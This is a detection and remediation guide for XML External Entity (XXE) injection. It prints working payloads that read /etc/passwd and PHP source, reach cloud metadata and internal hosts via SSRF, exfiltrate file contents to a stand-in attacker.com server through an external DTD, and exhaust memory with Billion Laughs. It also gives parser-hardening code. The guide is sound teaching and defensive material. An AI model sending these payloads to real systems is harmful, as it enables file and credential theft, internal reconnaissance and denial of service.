# XML External Entity (XXE) — CWE-611 Detection & Remediation Guide

## What Is XXE?
XXE injection occurs when XML input containing external entity references is processed by a weakly configured parser. This can lead to file disclosure, SSRF, denial of service, and remote code execution.

## OWASP Classification
- **OWASP Top 10**: A05:2021 — Security Misconfiguration
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **CVSS typical range**: 5.3–9.1 (Medium to Critical)

## Exploitation Techniques

### Basic File Reading
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>
```

```xml
<!-- Windows -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<data>&xxe;</data>
```

### Reading Application Source Code
```xml
<!-- PHP source via wrapper -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>
<data>&xxe;</data>
<!-- Decode the base64 output to read the source -->
```

### SSRF via XXE
```xml
<!-- Access cloud metadata -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<data>&xxe;</data>

<!-- Scan internal network -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://192.168.1.1:8080/">
]>
<data>&xxe;</data>
```

### Blind XXE (Out-of-Band Data Exfiltration)
When the application doesn't display the entity value in the response:
```xml
<!-- Step 1: Host this DTD on attacker server (evil.dtd) -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;

<!-- Step 2: Send this XML to the target -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">
  %remote;
]>
<data>trigger</data>
```

### Billion Laughs DoS
```xml
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<data>&lol4;</data>
<!-- Exponential expansion → memory exhaustion -->
```

### Common XXE Injection Points
- SOAP web services (XML body)
- File upload features accepting XML, SVG, DOCX (which contains XML)
- RSS/Atom feeds
- SAML authentication (XML-based SSO)
- API endpoints accepting `Content-Type: application/xml`

## Remediation

### Disable External Entities (Primary Defense)
```python
# Python — use defusedxml (safe by default)
import defusedxml.ElementTree as ET
tree = ET.parse("input.xml")

# Python — lxml (manually disable)
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, no_network=True)
tree = etree.parse("input.xml", parser)
```

```java
// Java — disable DOCTYPE declarations entirely
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
```

### Use JSON Instead of XML
If possible, switch to JSON. JSON parsers are not vulnerable to XXE.

## ZAP Detection
- **Scanner Plugin ID 90023**: XML External Entity Attack
- **Scanner Plugin ID 90017**: XSLT Injection
